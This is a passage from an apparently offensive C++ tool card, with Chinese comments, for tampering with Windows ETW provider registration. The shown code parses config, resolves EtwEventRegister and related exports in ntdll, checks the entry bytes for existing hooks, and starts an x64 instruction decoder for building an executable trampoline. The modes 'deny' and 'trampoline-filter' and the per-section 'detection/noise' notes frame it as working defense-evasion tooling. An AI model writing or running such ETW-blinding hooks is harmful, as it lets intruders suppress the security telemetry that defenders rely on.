            if (consume('}')) break;
            return fail(err, "expected , or }");
        }
        skipWs();
        if (pos_ != s_.size()) return fail(err, "trailing content");  // 顶层对象后不允许尾随内容
        return true;
    }

private:
    const std::string& s_;
    size_t pos_;

    char peek() const { return pos_ < s_.size() ? s_[pos_] : '\0'; }
    void skipWs() {
        while (pos_ < s_.size()) {
            char c = s_[pos_];
            if (c == ' ' || c == '\t' || c == '\n' || c == '\r') { ++pos_; continue; }
            break;
        }
    }
    bool consume(char c) {
        if (peek() == c) { ++pos_; return true; }
        return false;
    }
    bool fail(std::string& err, const char* m) {
        err = std::string(m) + " at " + std::to_string(pos_);
        return false;
    }

    // parseString：解析双引号字符串；转义只支持 RFC 8259 集合与 BMP \uXXXX。
    bool parseString(std::string& out, std::string& err) {
        if (!consume('"')) return fail(err, "expected string");
        out.clear();
        while (pos_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[pos_++]);
            if (c == '"') return true;
            if (c < 0x20) return fail(err, "control char in string");
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }
            if (pos_ >= s_.size()) return fail(err, "bad escape");
            char e = s_[pos_++];
            switch (e) {
                case '"': out.push_back('"'); break;
                case '\\': out.push_back('\\'); break;
                case '/': out.push_back('/'); break;
                case 'b': out.push_back('\b'); break;
                case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                case 'u': {
                    // \uXXXX：只转 BMP 内码点，代理对不支持，按 E_JSON 拒绝
                    if (pos_ + 4 > s_.size()) return fail(err, "short unicode escape");
                    unsigned cp = 0;
                    for (int i = 0; i < 4; ++i) {
                        char h = s_[pos_++];
                        cp <<= 4;
                        if (h >= '0' && h <= '9') cp |= static_cast<unsigned>(h - '0');
                        else if (h >= 'a' && h <= 'f') cp |= static_cast<unsigned>(h - 'a' + 10);
                        else if (h >= 'A' && h <= 'F') cp |= static_cast<unsigned>(h - 'A' + 10);
                        else return fail(err, "bad unicode hex");
                    }
                    if (cp >= 0xD800 && cp <= 0xDFFF) return fail(err, "surrogate unsupported");
                    if (cp < 0x80) out.push_back(static_cast<char>(cp));
                    else if (cp < 0x800) {
                        out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
                        out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
                    } else {
                        out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
                        out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
                        out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
                    }
                    break;
                }
                default: return fail(err, "unknown escape");
            }
        }
        return fail(err, "unterminated string");
    }

    bool parseLiteral(const char* lit) {
        size_t n = std::strlen(lit);
        if (s_.compare(pos_, n, lit) != 0) return false;
        pos_ += n;
        return true;
    }

    // parseValue：识别字段值类型，数值只记原文，容器整体跳过并标为 other。
    bool parseValue(JsonField& f, std::string& err) {
        char c = peek();
        if (c == '"') { f.type = 0; return parseString(f.value, err); }
        if (c == '-' || (c >= '0' && c <= '9')) {
            size_t start = pos_;
            if (peek() == '-') ++pos_;
            while (pos_ < s_.size() && std::isdigit(static_cast<unsigned char>(s_[pos_]))) ++pos_;
            if (pos_ < s_.size() && s_[pos_] == '.') {
                ++pos_;
                while (pos_ < s_.size() && std::isdigit(static_cast<unsigned char>(s_[pos_]))) ++pos_;
            }
            if (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E')) {
                ++pos_;
                if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;
                while (pos_ < s_.size() && std::isdigit(static_cast<unsigned char>(s_[pos_]))) ++pos_;
            }
            // 至少要有数字位，避免把单独负号当数值
            if (pos_ == start + (s_[start] == '-' ? 1 : 0)) return fail(err, "bad number");
            f.type = 1;
            f.value = s_.substr(start, pos_ - start);
            return true;
        }
        if (parseLiteral("true")) { f.type = 2; f.value = "true"; return true; }
        if (parseLiteral("false")) { f.type = 2; f.value = "false"; return true; }
        if (parseLiteral("null")) { f.type = 3; f.value = "null"; return true; }
        if (c == '[' || c == '{') {
            // 跳过嵌套数组/对象并保留原文；本卡配置字段不接受嵌套，类型校验会拒绝
            size_t start = pos_;
            int depth = 0;
            bool inStr = false, esc = false;
            while (pos_ < s_.size()) {
                char x = s_[pos_++];
                if (inStr) {
                    if (esc) esc = false;
                    else if (x == '\\') esc = true;
                    else if (x == '"') inStr = false;
                    continue;
                }
                if (x == '"') { inStr = true; continue; }
                if (x == '[' || x == '{') ++depth;
                else if (x == ']' || x == '}') {
                    if (--depth == 0) {
                        f.type = 3;
                        f.value = s_.substr(start, pos_ - start);
                        return true;
                    }
                    if (depth < 0) return fail(err, "unbalanced container");
                }
            }
            return fail(err, "unterminated container");
        }
        return fail(err, "unexpected value");
    }
};
```

条件：见卡头前提；配置 ≤1 MiB 且为 UTF-8 无 BOM；只解析顶层对象，嵌套值只跳过不求值；`\uD800`–`\uDFFF` 代理对一律拒绝。
检测/噪声：无独立行为，随主流程（配置加载）触发；解析在内存中进行，不访问网络、不写文件，错误信息只含解析位置与原因，不回显配置值。

### 3. 工具函数、GUID 解析与 JSON Lines 日志

本段提供后续各段共用的短工具：ASCII 小写、宽窄字符串互转、字节转十六进制、Win32 错误码格式化、GUID 文本解析/格式化/比较、JSON 字符串转义，以及符合 D02 第 4 节的 `emitLog`。日志固定写 `stderr`，不写文件，不打印配置原文、凭据或密钥。

```cpp
// EtwEventRegister返回值篡改.cpp 第 3/11 段：工具函数、GUID 解析与 JSON Lines 日志
// lowerAscii：仅转换 ASCII 字母，用于枚举与日志级别比较。
std::string lowerAscii(std::string s) {
    for (char& c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    return s;
}

// utf8ToWide：把 UTF-8 路径转为 UTF-16；非法序列返回空串，由调用方按参数错误处理。
std::wstring utf8ToWide(const std::string& s) {
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return L"";
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), &w[0], n);
    return w;
}

// wideToUtf8：把 UTF-16 路径/文本转为 UTF-8，用于日志与字符串比较。
std::string wideToUtf8(const std::wstring& w) {
    if (w.empty()) return "";
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return "";
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), static_cast<int>(w.size()), &s[0], n, nullptr, nullptr);
    return s;
}

// hexBytes：把字节序列格式化为大写、空格分隔的十六进制，便于日志对照入口字节。
std::string hexBytes(const BYTE* p, size_t n) {
    static const char* const kHex = "0123456789ABCDEF";
    std::string out;
    out.reserve(n * 3);
    for (size_t i = 0; i < n; ++i) {
        if (i) out.push_back(' ');
        out.push_back(kHex[p[i] >> 4]);
        out.push_back(kHex[p[i] & 0x0F]);
    }
    return out;
}

// hexU32：把 32 位无符号值格式化为 0x 加 8 位十六进制，用于状态码与保护属性。
std::string hexU32(ULONG v) {
    char b[24];
    std::snprintf(b, sizeof b, "0x%08lX", static_cast<unsigned long>(v));
    return b;
}

// winErrText：把 Win32 错误码格式化为十进制与十六进制，不调用 FormatMessage 以保持依赖最小。
std::string winErrText(DWORD e) {
    char b[48];
    std::snprintf(b, sizeof b, "winerr=%lu(0x%08lX)", static_cast<unsigned long>(e), static_cast<unsigned long>(e));
    return b;
}

// jsonEscape：按 JSON 规则转义字符串中的引号、反斜杠与控制字符，供日志 msg/err 使用。
std::string jsonEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char b[8];
                    std::snprintf(b, sizeof b, "\\u%04X", static_cast<unsigned>(c));
                    out += b;
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    return out;
}

// hexDigit：单个十六进制字符转数值，非法字符返回 false。
bool hexDigit(char c, unsigned& v) {
    if (c >= '0' && c <= '9') { v = static_cast<unsigned>(c - '0'); return true; }
    if (c >= 'a' && c <= 'f') { v = static_cast<unsigned>(c - 'a' + 10); return true; }
    if (c >= 'A' && c <= 'F') { v = static_cast<unsigned>(c - 'A' + 10); return true; }
    return false;
}

// guidFromString：解析 8-4-4-4-12 形式的 GUID 文本，花括号可有可无；非法返回 false。
bool guidFromString(const std::string& in, GUID& out) {
    std::string s = in;
    if (s.size() == 38 && s.front() == '{' && s.back() == '}') s = s.substr(1, 36);
    if (s.size() != 36) return false;
    if (s[8] != '-' || s[13] != '-' || s[18] != '-' || s[23] != '-') return false;
    auto readHex = [&](size_t pos, size_t n, uint32_t& v) -> bool {
        v = 0;
        for (size_t i = 0; i < n; ++i) {
            unsigned x = 0;
            if (!hexDigit(s[pos + i], x)) return false;
            v = (v << 4) | x;
        }
        return true;
    };
    uint32_t a = 0, b = 0, c = 0, d = 0;
    if (!readHex(0, 8, a) || !readHex(9, 4, b) || !readHex(14, 4, c) || !readHex(19, 4, d)) return false;
    out.Data1 = a;
    out.Data2 = static_cast<unsigned short>(b);
    out.Data3 = static_cast<unsigned short>(c);
    // 第 4 段 4 位十六进制对应 Data4[0..1] 大端，第 5 段 12 位对应 Data4[2..7]
    out.Data4[0] = static_cast<unsigned char>((d >> 8) & 0xFF);
    out.Data4[1] = static_cast<unsigned char>(d & 0xFF);
    for (size_t i = 0; i < 6; ++i) {
        uint32_t bv = 0;
        if (!readHex(24 + i * 2, 2, bv)) return false;
        out.Data4[2 + i] = static_cast<unsigned char>(bv & 0xFF);
    }
    return true;
}

// guidToString：按注册表/工具常见大写带花括号格式输出 GUID，用于日志。
std::string guidToString(const GUID& g) {
    char b[64];
    std::snprintf(b, sizeof b, "{%08lX-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X}",
                  static_cast<unsigned long>(g.Data1), static_cast<unsigned>(g.Data2),
                  static_cast<unsigned>(g.Data3), static_cast<unsigned>(g.Data4[0]),
                  static_cast<unsigned>(g.Data4[1]), static_cast<unsigned>(g.Data4[2]),
                  static_cast<unsigned>(g.Data4[3]), static_cast<unsigned>(g.Data4[4]),
                  static_cast<unsigned>(g.Data4[5]), static_cast<unsigned>(g.Data4[6]),
                  static_cast<unsigned>(g.Data4[7]));
    return b;
}

// sameGuid：按字节比较两个 GUID，避免引入 ole32 的 IsEqualGUID 依赖。
bool sameGuid(const GUID& a, const GUID& b) {
    return std::memcmp(&a, &b, sizeof(GUID)) == 0;
}

// emitLog：按 D02 第 4 节输出单行 JSON Lines 到 stderr；msg 截断到 ≤256 字节并避免切在 UTF-8 续字节。
void emitLog(LogLevel lv, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1) {
    if (static_cast<int>(lv) < static_cast<int>(g_logLevel)) return;  // 低于当前级别不输出
    static const char* const kLevels[] = {"DEBUG", "INFO", "WARN", "ERROR"};
    std::string m = msg;
    if (m.size() > 256) {
        size_t cut = 256;
        // 回退到 UTF-8 字符边界，避免截断成非法序列
        while (cut > 0 && (static_cast<unsigned char>(m[cut]) & 0xC0) == 0x80) --cut;
        m.resize(cut);
    }
    SYSTEMTIME st{};
    GetSystemTime(&st);  // 使用 UTC，保证 ts 以 Z 结尾
    std::fprintf(stderr,
                 "{\"ts\":\"%04u-%02u-%02uT%02u:%02u:%02u.%03uZ\",\"level\":\"%s\",\"component\":\"%s\","
                 "\"event\":\"%s\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":%d,\"msg\":\"%s\"",
                 static_cast<unsigned>(st.wYear), static_cast<unsigned>(st.wMonth), static_cast<unsigned>(st.wDay),
                 static_cast<unsigned>(st.wHour), static_cast<unsigned>(st.wMinute), static_cast<unsigned>(st.wSecond),
                 static_cast<unsigned>(st.wMilliseconds), kLevels[static_cast<int>(lv)], kComponent, event, rc,
                 jsonEscape(m).c_str());
    if (err && *err) std::fprintf(stderr, ",\"err\":\"%s\"", jsonEscape(err).c_str());
    if (bytes >= 0) std::fprintf(stderr, ",\"bytes\":%lld", bytes);
    std::fputs("}\n", stderr);
    std::fflush(stderr);
}
```

条件：见卡头前提；日志级别由 `g_logLevel` 控制；`event` 与 `component` 由调用方传入固定字符串，不接受外部输入。
检测/噪声：`emitLog` 只写 `stderr`，不写磁盘文件、不走网络；`config.loaded` 等事件是本程序自产记录，需与外部 ETW 会话采集区分；`msg` 不打印配置原文、GUID 之外的凭据与密钥。

### 4. 命令行解析、配置文件读取与四层配置合并

本段解析 `--config`、`--log-level`、`--patch-mode`、`--provider-guid`、`--hold-ms`、`--selftest`、`--help` 等命令行选项，以 `CreateFileW` 读取配置文件（区分不存在、拒绝访问、超 1 MiB），校验 BOM、UTF-8、JSON 语法与未知字段，再按 `命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏` 合并出 `Config`，逐项校验枚举与 GUID 格式。失败按 D02 映射退出 1/3/4。

```cpp
// EtwEventRegister返回值篡改.cpp 第 4/11 段：命令行解析、配置文件读取与四层配置合并
// RawOptions：命令行层原始选项与出现标记；空串不等于未提供，故用 has* 显式区分。
struct RawOptions {
    bool help = false;
    bool selftest = false;
    std::string config, logLevel, patchMode, providerGuid, holdMs;
    bool hasConfig = false, hasLogLevel = false, hasPatchMode = false, hasProviderGuid = false, hasHoldMs = false;
};

// parseArgs：解析命令行；未知参数、缺值或空值一律 E_ARG 退出 1。
RawOptions parseArgs(int argc, char** argv) {
    RawOptions o;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto needValue = [&](const char* name) -> std::string {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", std::string("missing value for ") + name);
            std::string v = argv[++i];
            if (v.empty()) throw CardError(1, "E_ARG", std::string("empty value for ") + name);
            return v;
        };
        if (a == "--help" || a == "-h") o.help = true;
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--config") { o.config = needValue("--config"); o.hasConfig = true; }
        else if (a == "--log-level") { o.logLevel = needValue("--log-level"); o.hasLogLevel = true; }
        else if (a == "--patch-mode") { o.patchMode = needValue("--patch-mode"); o.hasPatchMode = true; }
        else if (a == "--provider-guid") { o.providerGuid = needValue("--provider-guid"); o.hasProviderGuid = true; }
        else if (a == "--hold-ms") { o.holdMs = needValue("--hold-ms"); o.hasHoldMs = true; }
        else throw CardError(1, "E_ARG", "unknown option: " + a);
    }
    return o;
}

// readWholeFile：以 CreateFileW 读取整个文件并限制 ≤1 MiB；区分不存在/被拒/过大/读取失败。
bool readWholeFile(const std::string& path, std::string& out, DWORD& lastErr, bool& denied) {
    out.clear();
    lastErr = 0;
    denied = false;
    std::wstring w = utf8ToWide(path);
    if (w.empty()) { lastErr = ERROR_INVALID_NAME; return false; }
    HANDLE h = CreateFileW(w.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        lastErr = GetLastError();
        denied = (lastErr == ERROR_ACCESS_DENIED);
        return false;
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || static_cast<unsigned long long>(sz.QuadPart) > kMaxCfgBytes) {
        CloseHandle(h);
        lastErr = ERROR_FILE_TOO_LARGE;
        return false;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    DWORD got = 0;
    // 空文件合法进入后续空内容校验（E_JSON）；非空文件必须一次读满
    if (!out.empty() && (!ReadFile(h, &out[0], static_cast<DWORD>(out.size()), &got, nullptr) || got != out.size())) {
        lastErr = GetLastError();
        CloseHandle(h);
        return false;
    }
    CloseHandle(h);
    return true;
}

// parseLogLevel / parsePatchMode / modeName：枚举文本与内部枚举互转；非法输入返回 false。
bool parseLogLevel(const std::string& in, LogLevel& out) {
    std::string s = lowerAscii(in);
    if (s == "debug") { out = LogLevel::Debug; return true; }
    if (s == "info") { out = LogLevel::Info; return true; }
    if (s == "warn") { out = LogLevel::Warn; return true; }
    if (s == "error") { out = LogLevel::Error; return true; }
    return false;
}
bool parsePatchMode(const std::string& in, PatchMode& out) {
    std::string s = lowerAscii(in);
    if (s == "deny") { out = PatchMode::Deny; return true; }
    if (s == "trampoline-filter") { out = PatchMode::TrampolineFilter; return true; }
    return false;
}
const char* modeName(PatchMode m) { return m == PatchMode::Deny ? "deny" : "trampoline-filter"; }
const char* logLevelName(LogLevel l) {
    static const char* const kNames[] = {"DEBUG", "INFO", "WARN", "ERROR"};
    return kNames[static_cast<int>(l)];
}

// loadConfig：按 D02 第 3.2 节顺序读取配置文件与环境变量、合并四层来源并校验最终值。
Config loadConfig(const RawOptions& o) {
    Config c;
    // 第 1 层入口路径：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT；显式指定但不存在按 E_ARG
    const char* envCfg = std::getenv("CSKF_CONFIG");
    bool explicitCfg = o.hasConfig || (envCfg && *envCfg);
    c.configPath = o.hasConfig ? o.config : ((envCfg && *envCfg) ? envCfg : CSKF_CONFIG_DEFAULT);
    std::string vLog, vMode, vGuid;
    bool hasLog = false, hasMode = false, hasGuid = false;

    // 第 2 层：读取并解析 JSON 文件；默认路径不存在可跳过，显式路径不存在退出 1
    std::string raw;
    DWORD werr = 0;
    bool denied = false;
    if (readWholeFile(c.configPath, raw, werr, denied)) {
        if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&
            static_cast<unsigned char>(raw[1]) == 0xBB && static_cast<unsigned char>(raw[2]) == 0xBF)
            throw CardError(3, "E_JSON", "config has UTF-8 BOM");
        if (raw.empty()) throw CardError(3, "E_JSON", "config is empty");
        if (!isValidUtf8(raw)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        std::vector<JsonField> fields;
        JsonParser parser(raw);
        std::string perr;
        if (!parser.parseObject(fields, perr)) throw CardError(3, "E_JSON", "config JSON error: " + perr);
        c.jsonLoaded = true;
        // 未知字段只记字段名（截断到 64 字符），不打印字段值
        for (const auto& f : fields) {
            if (f.key != "log_level" && f.key != "patch_mode" && f.key != "provider_guid")
                emitLog(LogLevel::Warn, "config.unknown", 0, "unknown config field: " + f.key.substr(0, 64));
        }
        // 已知字段必须是字符串；数字/布尔/容器按 E_VERIFY 退出 3
        for (const auto& f : fields) {
            if (f.key == "log_level") {
                if (f.type != 0) throw CardError(3, "E_VERIFY", "field type not string: log_level");
                vLog = f.value; hasLog = true;
            } else if (f.key == "patch_mode") {
                if (f.type != 0) throw CardError(3, "E_VERIFY", "field type not string: patch_mode");
                vMode = f.value; hasMode = true;
            } else if (f.key == "provider_guid") {
                if (f.type != 0) throw CardError(3, "E_VERIFY", "field type not string: provider_guid");
                vGuid = f.value; hasGuid = true;
            }
        }
    } else if (denied) {
        throw CardError(4, "E_PERM", "config read denied: " + c.configPath);
    } else if (werr == ERROR_FILE_TOO_LARGE) {
        throw CardError(3, "E_JSON", "config exceeds 1 MiB");
    } else if (explicitCfg) {
        throw CardError(1, "E_ARG", "config not found: " + c.configPath);
    } else {
        emitLog(LogLevel::Warn, "config.default_missing", 0, "default config absent; using env/cli/defaults");
    }

    // 第 3 层：环境变量（非空才覆盖 JSON）
    const char* e = nullptr;
    if ((e = std::getenv("CSKF_LOG_LEVEL")) && *e) { vLog = e; hasLog = true; }
    if ((e = std::getenv("CSKF_PATCH_MODE")) && *e) { vMode = e; hasMode = true; }
    if ((e = std::getenv("CSKF_PROVIDER_GUID")) && *e) { vGuid = e; hasGuid = true; }

    // 第 4 层：命令行最高优先级
    if (o.hasLogLevel) { vLog = o.logLevel; hasLog = true; }
    if (o.hasPatchMode) { vMode = o.patchMode; hasMode = true; }
    if (o.hasProviderGuid) { vGuid = o.providerGuid; hasGuid = true; }

    // 兜底默认宏后逐项校验；非法枚举与 GUID 归 E_ARG(1)
    if (!hasLog) vLog = CSKF_LOG_LEVEL_DEFAULT;
    if (!hasMode) vMode = CSKF_PATCH_MODE_DEFAULT;
    if (!hasGuid) vGuid = CSKF_PROVIDER_GUID_DEFAULT;
    if (!parseLogLevel(vLog, c.logLevel)) throw CardError(1, "E_ARG", "invalid log level: " + vLog);
    if (!parsePatchMode(vMode, c.mode)) throw CardError(1, "E_ARG", "invalid patch mode: " + vMode);
    if (!guidFromString(vGuid, c.providerGuid))
        throw CardError(1, "E_ARG", "invalid provider GUID (expect 8-4-4-4-12 hex): " + vGuid);
    c.providerGuidText = guidToString(c.providerGuid);

    // --hold-ms 为程序自有选项：只取命令行，非十进制数字或超过 60000 退出 1
    if (o.hasHoldMs) {
        bool digits = !o.holdMs.empty();
        for (char ch : o.holdMs) if (!std::isdigit(static_cast<unsigned char>(ch))) digits = false;
        if (!digits) throw CardError(1, "E_ARG", "hold-ms must be decimal digits");
        unsigned long v = std::strtoul(o.holdMs.c_str(), nullptr, 10);
        if (v > kMaxHoldMs) throw CardError(1, "E_ARG", "hold-ms exceeds 60000");
        c.holdMs = static_cast<DWORD>(v);
    }
    c.selftest = o.selftest;
    c.help = o.help;
    return c;
}
```

条件：见卡头前提；配置文件 ≤1 MiB、UTF-8 无 BOM、合法 JSON 对象；默认配置不存在时记 WARN 继续，显式 `--config`/`CSKF_CONFIG` 不存在退出 1；环境变量与命令行值非空才生效。
检测/噪声：不产生内存改写、provider 注册或事件触发；`config.loaded` 只记日志级别、模式、GUID、保持毫秒与 `json_loaded`；`config.unknown` 只记字段名，不打印字段值。

### 5. ntdll 模块与导出解析、入口页校验

本段确认 `ntdll.dll` 来自 System32、解析 `EtwEventRegister`/`EtwEventUnregister`/`EtwEventWrite` 三个导出并校验地址落在 `ntdll` 映像内，随后检查 `EtwEventRegister` 入口页为已提交的可执行映像页并保存基线保护与入口首 16 字节。导出缺失时 `EtwEventRegister` 记 `export.absent` 并按 `E_NOT_FOUND` 退出 1 提示回退到写入路径补丁卡；入口首字节疑似已有跳转 hook 时记 `hook.reject` 退出 3。

```cpp
// EtwEventRegister返回值篡改.cpp 第 5/11 段：ntdll 模块与导出解析、入口页校验
// ResolvedApi：解析后的 ntdll 模块、三个导出入口与入口页基线信息。
struct ResolvedApi {
    HMODULE ntdll = nullptr;
    void* entryRegister = nullptr;
    DWORD entryProtect = 0;
    BYTE head[16] = {};
    size_t headLen = 0;
};

// addrInImage：按 PE32+ 头校验地址是否落在模块 SizeOfImage 范围内，拒绝跳到其他模块的转发。
bool addrInImage(HMODULE m, const void* p) {
    const BYTE* base = reinterpret_cast<const BYTE*>(m);
    const IMAGE_DOS_HEADER* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    const IMAGE_NT_HEADERS64* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    const BYTE* q = reinterpret_cast<const BYTE*>(p);
    return q >= base && q < base + nt->OptionalHeader.SizeOfImage;
}

// resolveNtdllApi：校验模块路径、解析三个导出、检查入口页保护与首字节；失败按 D02 退出码抛出。
ResolvedApi resolveNtdllApi() {
    ResolvedApi api;
    // GetModuleHandleW 只取已加载模块，不触发新的 DLL 加载
    api.ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!api.ntdll) throw CardError(3, "E_VERIFY", "ntdll.dll is not loaded in current process");

    // 比对模块实际路径必须是 System32\ntdll.dll，防止同名模块替换
    WCHAR modPath[MAX_PATH] = {};
    WCHAR sysDir[MAX_PATH] = {};
    if (GetModuleFileNameW(api.ntdll, modPath, MAX_PATH) == 0 || GetSystemDirectoryW(sysDir, MAX_PATH) == 0)
        throw CardError(2, "E_INTERNAL", "cannot query ntdll module path");
    std::wstring expect = std::wstring(sysDir) + L"\\ntdll.dll";
    if (_wcsicmp(modPath, expect.c_str()) != 0)
        throw CardError(3, "E_VERIFY", "ntdll.dll is not loaded from System32");
    emitLog(LogLevel::Info, "module.loaded", 0, "ntdll.dll loaded from System32");

    // 解析 EtwEventRegister；缺失则提示回退到写入路径补丁卡，不隐式替换其它导出
    FARPROC fReg = GetProcAddress(api.ntdll, "EtwEventRegister");
    if (!fReg) {
        emitLog(LogLevel::Error, "export.absent", 1, "EtwEventRegister export not found in ntdll",
                "E_NOT_FOUND: fallback to EtwEventWrite/EtwEventWriteString patch cards");
        throw CardError(1, "E_NOT_FOUND", "EtwEventRegister export absent in ntdll");
    }
    if (!addrInImage(api.ntdll, reinterpret_cast<const void*>(fReg)))
        throw CardError(3, "E_VERIFY", "EtwEventRegister address outside ntdll image");

    // EtwEventUnregister 用于方案 B 注销命中句柄，EtwEventWrite 用于基线/对照写入观测
    FARPROC fUnreg = GetProcAddress(api.ntdll, "EtwEventUnregister");
    FARPROC fWrite = GetProcAddress(api.ntdll, "EtwEventWrite");
    if (!fUnreg || !fWrite || !addrInImage(api.ntdll, reinterpret_cast<const void*>(fUnreg)) ||
        !addrInImage(api.ntdll, reinterpret_cast<const void*>(fWrite)))
        throw CardError(3, "E_VERIFY", "EtwEventUnregister/EtwEventWrite export missing or outside ntdll");

    api.entryRegister = reinterpret_cast<void*>(fReg);
    g_pfnOrigRegister = reinterpret_cast<PFN_EtwEventRegister>(fReg);
    g_pfnOrigUnregister = reinterpret_cast<PFN_EtwEventUnregister>(fUnreg);
    g_pfnOrigWrite = reinterpret_cast<PFN_EtwEventWrite>(fWrite);

    // 记录 RVA 便于与不同 Windows 构建的 ntdll 对照
    const BYTE* base = reinterpret_cast<const BYTE*>(api.ntdll);
    ULONG rva = static_cast<ULONG>(reinterpret_cast<const BYTE*>(api.entryRegister) - base);
    emitLog(LogLevel::Info, "export.resolved", 0, "EtwEventRegister resolved rva=" + hexU32(rva));

    // 入口必须位于已提交、可执行的 MEM_IMAGE 页，并保存基线保护供恢复核对
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(api.entryRegister, &mbi, sizeof(mbi)) == 0)
        throw CardError(2, "E_INTERNAL", "VirtualQuery(EtwEventRegister) failed: " + winErrText(GetLastError()));
    const DWORD execMask = PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY;
    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE || (mbi.Protect & execMask) == 0)
        throw CardError(3, "E_VERIFY", "EtwEventRegister entry page is not committed executable image page");
    api.entryProtect = mbi.Protect;
    api.headLen = sizeof(api.head);
    std::memcpy(api.head, api.entryRegister, api.headLen);

    // 初步检查常见 inline hook 跳转：E9 rel32 或 FF 25；覆盖前拒绝，不破坏他人钩子
    if (api.head[0] == 0xE9 || (api.head[0] == 0xFF && api.head[1] == 0x25)) {
        emitLog(LogLevel::Error, "hook.reject", 3, "entry starts with jump opcode; bytes=" + hexBytes(api.head, 8),
                "E_VERIFY: pre-existing hook suspected");
        throw CardError(3, "E_VERIFY", "EtwEventRegister entry looks already hooked");
    }
    emitLog(LogLevel::Info, "entry.checked", 0,
            "entry bytes=" + hexBytes(api.head, 8) + " protect=" + hexU32(mbi.Protect));
    return api;
}
```

条件：见卡头前提；`ntdll.dll` 已加载且路径为 System32、含三个导出；入口页当前可执行；本段只读，不改内存、不注册 provider。
检测/噪声：`GetProcAddress` 与 `VirtualQuery` 为进程内只读查询；`module.loaded`/`export.resolved`/`entry.checked` 为自产日志；`hook.reject` 只说明入口首字节疑似跳转，不等同于已完成磁盘比对。

### 6. x64 指令长度解码与 trampoline 构造

本段为 `trampoline-filter` 模式准备可调用的原函数入口：最小 x64 指令长度解码器按前缀、REX、操作码与 ModRM/SIB/位移/立即数计算长度，拒绝 RIP 相对寻址、相对跳转/调用与未支持操作码；`buildTrampoline` 从 `EtwEventRegister` 入口复制完整的 ≥12 字节指令到新分配的 `PAGE_EXECUTE_READWRITE` 页，再追加 12 字节 `48 B8 <原入口+N> FF E0` 回跳，形成可当作原函数调用的 trampoline。失败归 `E_VERIFY`（3），分配页被拒归 `E_PERM`（4）。

```cpp
// EtwEventRegister返回值篡改.cpp 第 6/11 段：x64 指令长度解码与 trampoline 构造
// InsnInfo：单条指令的解码结果；len 为总字节数，ok=false 表示不可安全复制。
struct InsnInfo {
    size_t len = 0;
    bool ok = false;
};

// advanceModRm：推进 ModRM（及 SIB/位移）字节；RIP 相对寻址（mod=0,rm=5）返回 false，禁止复制。
bool advanceModRm(const BYTE* p, size_t avail, size_t& pos) {
    if (pos >= avail) return false;
    BYTE modrm = p[pos++];
    BYTE mod = static_cast<BYTE>(modrm >> 6);
    BYTE rm = static_cast<BYTE>(modrm & 7);
    if (mod == 3) return true;  // 寄存器寻址，无后续字节
    if (rm == 4) {
        // 存在 SIB 字节：base=5 且 mod=0 时后跟 disp32（不是 RIP 相对）
        if (pos >= avail) return false;
        BYTE sib = p[pos++];
        BYTE sibBase = static_cast<BYTE>(sib & 7);
        if (mod == 0 && sibBase == 5) {
            if (pos + 4 > avail) return false;
            pos += 4;
            return true;
        }
    } else if (mod == 0 && rm == 5) {
        return false;  // RIP 相对寻址，复制到 trampoline 后位移失效
    }
    if (mod == 1) {
        if (pos + 1 > avail) return false;
        pos += 1;
    } else if (mod == 2) {
        if (pos + 4 > avail) return false;
        pos += 4;
    }
    return true;
}

